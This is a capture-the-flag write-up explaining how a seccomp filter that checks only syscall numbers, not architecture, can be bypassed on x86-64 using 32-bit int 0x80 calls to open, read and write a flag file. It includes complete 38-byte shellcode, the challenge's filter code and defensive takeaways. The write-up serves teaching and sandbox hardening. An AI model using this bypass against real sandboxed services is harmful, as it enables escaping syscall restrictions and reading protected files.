---
title: "Bypassing seccomp with int 0x80 | BSides Algiers 2k26 64ToWhat writeup"
summary: "A challenge that blocks open, read, and execve with seccomp, then runs 40 bytes of machine code. The rules do not check arch, so I read the flag with 38 bytes of code that call 32-bit open, read, and write through int 0x80."
comment: "The seccomp rules just forget to check arch, and the whole 64-bit ban goes right past them. One-line oversights like this are the ones that hurt most."
---

A writeup of "64ToWhat", a pwn challenge from BSides Algiers 2k26 CTF. The seccomp rules look only at the system call number, so you can walk right through the 32-bit entry point `int 0x80`.

> One shellcode to rule them all.
>
> The flag is in `flag.txt`.

- Connection: Press "Start Instance" on the CTF page to get `ncat --ssl-verify <host> 443` (one server per team, expires after 30 minutes)
- Files: `chall` (x86-64 ELF), `main.c`
- Tags: retf, shellcode, pwn, seccomp
- Flag: `shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}`

## First look

```c
#define CODE    0x40404000
#define SC_SIZE 0x28

int main(void) {
    ...
    unsigned char *code = mmap((void *)CODE, PAGE, PROT_READ | PROT_WRITE | PROT_EXEC,
                               MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    printf("Shellcode: ");
    if (read(0, code, SC_SIZE) <= 0) exit(1);     // up to 40 bytes

    sandbox();                                     // apply seccomp
    ((void (*)(void))code)();                      // jump
```

- It creates a readable, writable, executable page at address `0x40404000` (**an address that fits in 32 bits**).
- The machine code is at most **40 bytes**.
- Before jumping, it applies seccomp (a system call filter).

The seccomp rules have the form "kill these numbers, allow the rest".

```c
BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),   // reads only the number
BPF_JUMP(BPF_JMP | BPF_JGE | BPF_K, 0x40000000, 0, 1),   /* no x32 ABI */
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
DENY(0),    /* read    */
DENY(2),    /* open    */
DENY(257),  /* openat  */
DENY(59),   /* execve  */
...          // also pread64, readv, recvfrom, openat2, fork, clone, ptrace, io_uring, etc.
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
```

All the 64-bit "open", "read", and "execute" calls are blocked. `write` (1) is allowed.

## The hole

The rules look only at `seccomp_data.nr` (the system call number). **They do not look at `seccomp_data.arch` (which calling convention is used).**

Linux on x86-64 has more than one system call entry point.

| Entry point | Table used | open | read | write |
|---|---|---|---|---|
| `syscall` | 64-bit | 2 | 0 | 1 |
| `int 0x80` | 32-bit (i386) | 5 | 3 | 4 |

If you call number 5 through `int 0x80`, the kernel runs the 32-bit `open`. But from the rules' point of view, "number 5" is the 64-bit `fstat`, which is not on the deny list. Likewise, 3 (64-bit `close`) and 4 (`stat`) pass.

The x32 numbers (`0x40000000` and up) are carefully blocked, but the i386 entry point was left open.

## Attack

### The 32-bit calling convention

With `int 0x80`, the number goes in `eax` and the arguments in `ebx`, `ecx`, and `edx`. Arguments are truncated to 32 bits, so a pointer must be an address below 4GB. That is why the page is placed at `0x40404000`.

### `retf` was not needed

The intended solution, hinted by the tags and the flag (`retf to 0x23`), is to switch the code segment to `0x23` with `retf`, enter 32-bit mode, and then run `int 0x80`.

But running `int 0x80` while still in 64-bit mode enters the same 32-bit entry point. Without the switch instruction the code is shorter, so I went with that.

### Machine code (38 bytes)

```
bb 1e 40 40 40      mov  ebx, 0x4040401e    ; address of "flag.txt" (end of the code)
31 c9               xor  ecx, ecx           ; O_RDONLY
6a 05 58            push 5 ; pop rax        ; i386 open
cd 80               int  0x80               ; eax = fd

93                  xchg eax, ebx           ; ebx = fd, eax = path address
91                  xchg eax, ecx           ; ecx = path address (reused as the read buffer), eax = 0
6a 7f 5a            push 0x7f ; pop rdx     ; 127 bytes
b0 03               mov  al, 3              ; i386 read
cd 80               int  0x80               ; eax = bytes read

92                  xchg eax, edx           ; edx = length
6a 04 58            push 4 ; pop rax        ; i386 write
6a 01 5b            push 1 ; pop rbx        ; stdout
cd 80               int  0x80

66 6c 61 67 2e 74 78 74      "flag.txt"
```

Tricks to fit in 40 bytes:

- `push n; pop reg` is 3 bytes. It is shorter than `mov eax, 5` (5 bytes).
- `xchg eax, reg` is 1 byte. I use it to pass return values along.
- I do not set up a separate read buffer. I overwrite the space where the path string sits.
- For the string's terminating 0, I rely on the `mmap`ed page being filled with zeros.

After sending, it prints the flag and then crashes (it runs into broken instructions after that). The output is already done, so that is fine.

### Sending

The connection uses TLS.

```python
ctx = ssl.create_default_context()
s = ctx.wrap_socket(socket.create_connection((host, 443), timeout=15), server_hostname=host)
# wait for "Shellcode: ", send 40 bytes, print what comes back
```

## Output

```
shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```

## Pitfalls

On an Apple Silicon Mac, under amd64 emulation (Docker), setting up seccomp failed and `int 0x80` did not work either. I could not test locally, so I sent it once to the real server and it worked. Challenges that depend on fine kernel behavior like this sometimes cannot be reproduced under emulation.

## Takeaways

- With seccomp rules, the standard first step is to check `arch`. If you look only at the number, a different entry point (i386, x32) can call a different operation with the same number.
- A "deny list" style of rules breaks as soon as you find one gap. An "allow list" style is stronger.
- As a backup, I also prepared a 36-byte version that does only `open` through `int 0x80` and outputs with the 64-bit `sendfile` (number 40, not denied).
